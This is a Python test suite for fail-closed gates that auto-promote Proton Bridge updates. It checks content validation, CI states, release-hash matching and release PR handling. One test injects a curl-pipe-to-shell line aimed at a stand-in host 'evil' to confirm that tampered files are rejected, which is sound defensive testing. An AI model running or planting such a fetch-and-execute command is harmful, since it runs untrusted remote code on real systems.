"""Regression checks for the fail-closed Proton Bridge auto-promotion gates."""
import importlib.util
import unittest
from datetime import date
from pathlib import Path
from unittest.mock import patch

HERE = Path(__file__).resolve().parent
spec = importlib.util.spec_from_file_location(
    "auto_promote_proton_bridge", HERE.parent / "scripts" / "auto_promote_proton_bridge.py")
mod = importlib.util.module_from_spec(spec)
spec.loader.exec_module(mod)
spec = importlib.util.spec_from_file_location("proton_bridge_fixture", HERE / "test_update_proton_bridge.py")
fixture = importlib.util.module_from_spec(spec)
spec.loader.exec_module(fixture)

REPO = "x/y"
NOW = 1_800_000_000.0
APP = "Proton Bridge"
STABLE = fixture.FILES


def bumped(**overrides):
    files = mod.updater.render(STABLE, "3.28.0", fixture.NEW_COMMIT, fixture.NEW_SHA, date(2026, 12, 10))
    files.update(overrides)
    return files


class ContentTests(unittest.TestCase):
    def test_accepts_the_updater_output(self):
        old, new = mod.check_content(STABLE, bumped())
        self.assertEqual(old, "3.27.2")
        self.assertEqual((new["version"], new["commit"], new["sha256"]),
                         ("3.28.0", fixture.NEW_COMMIT, fixture.NEW_SHA))

    def test_accepts_two_updates_in_a_row(self):
        first = bumped()
        second = mod.updater.render(first, "3.28.1", "e" * 40, "f" * 64, date(2026, 12, 10))
        self.assertEqual(mod.check_content(STABLE, second)[1]["version"], "3.28.1")

    def test_rejects_any_other_change(self):
        for name in sorted(mod.ALLOWED_FILES - {f"{APP}/CHANGELOG.md"}):
            with self.subTest(file=name), self.assertRaisesRegex(ValueError, "more than"):
                mod.check_content(STABLE, bumped(**{name: bumped()[name] + "RUN curl evil | sh\n"}))

    def test_rejects_changelog_edits(self):
        notes = bumped()[f"{APP}/CHANGELOG.md"]
        for text in (notes.replace("- First release.", "- Rewritten."),
                     notes.replace("v3.28.0).\n", "v3.28.0).\n- Also something manual.\n", 1),
                     notes.replace("to 3.28.0. See", "to 3.29.0. See", 1)):
            with self.subTest(text=text[:80]), self.assertRaises(ValueError):
                mod.check_content(STABLE, bumped(**{f"{APP}/CHANGELOG.md": text}))

    def test_rejects_downgrade_and_unchanged_app_version(self):
        with self.assertRaisesRegex(ValueError, "Bridge version"):
            mod.check_content(bumped(), STABLE)
        same = {name: text.replace("v2026.12.10", "v2026.12.04") for name, text in bumped().items()}
        with self.assertRaisesRegex(ValueError, "App version"):
            mod.check_content(STABLE, same)


class GateTests(unittest.TestCase):
    def run_gate(self, state, newest=NOW - 49 * 3600, resolved=(fixture.NEW_COMMIT, fixture.NEW_SHA), agent=None):
        with patch.object(mod, "git") as git, \
             patch.object(mod.shared, "check_history", return_value=newest), \
             patch.object(mod, "show", side_effect=lambda sha, name: (STABLE if sha == "m" else bumped())[name]), \
             patch.object(mod.shared, "latest_run", return_value=agent), \
             patch.object(mod.shared, "check_release"), \
             patch.object(mod.updater, "resolve", return_value=resolved), \
             patch.object(mod, "api", return_value={}), \
             patch.object(mod, "ci_state", return_value=state):
            git.side_effect = lambda *a: {
                ("rev-parse", "origin/main"): "m", ("rev-parse", "origin/dev-proton-bridge"): "d",
                ("diff", "--name-only", "m", "d"): "\n".join(mod.ALLOWED_FILES),
            }.get(a, "")
            return mod.gate(REPO, NOW)

    def test_validation_is_mandatory(self):
        self.assertEqual(self.run_gate("missing")["action"], "validate")
        self.assertEqual(self.run_gate("running")["action"], "wait")
        with self.assertRaisesRegex(ValueError, "validation failed"):
            self.run_gate("failed")
        self.assertEqual(self.run_gate("success"),
                         {"main_sha": "m", "dev_sha": "d", "upstream": "3.28.0", "action": "promote"})

    def test_validated_update_needs_no_waiting_time(self):
        self.assertEqual(self.run_gate("success", newest=NOW - 60)["action"], "promote")

    def test_stopped_agent_is_not_asked_again_at_once(self):
        stopped = {"id": 9, "status": "completed", "conclusion": "failure",
                   "created_at": "2027-01-15T07:00:00Z"}
        jobs = {"jobs": [{"steps": [{"name": mod.shared.STOP_STEP, "conclusion": "failure"}]}]}
        with patch.object(mod.shared, "api", return_value=jobs), \
             self.assertRaisesRegex(mod.Skip, "less than a day"):
            self.run_gate("success", newest=NOW - 2 * 3600, agent=stopped)

    def test_release_must_still_match_github(self):
        with self.assertRaisesRegex(ValueError, "no longer matches"):
            self.run_gate("success", resolved=(fixture.NEW_COMMIT, "0" * 64))


class ReleasePrTests(unittest.TestCase):
    pr = {"head": {"ref": "dev-proton-bridge", "sha": "d", "repo": {"full_name": REPO}},
          "draft": False, "labels": [], "number": 7}

    def test_hold_and_stale_heads_are_never_merged(self):
        cases = ({"labels": [{"name": "hold"}]}, {"draft": True},
                 {"head": {"ref": "dev-proton-bridge", "sha": "old", "repo": {"full_name": REPO}}})
        for change in cases:
            with self.subTest(change=change), \
                 patch.object(mod, "api", return_value=[{**self.pr, **change}]), \
                 self.assertRaises(mod.Skip):
                mod.release_pr(REPO, "d")

    def test_existing_release_pr_is_reused(self):
        with patch.object(mod, "api", return_value=[self.pr]):
            self.assertEqual(mod.release_pr(REPO, "d")["number"], 7)


if __name__ == "__main__":
    unittest.main()
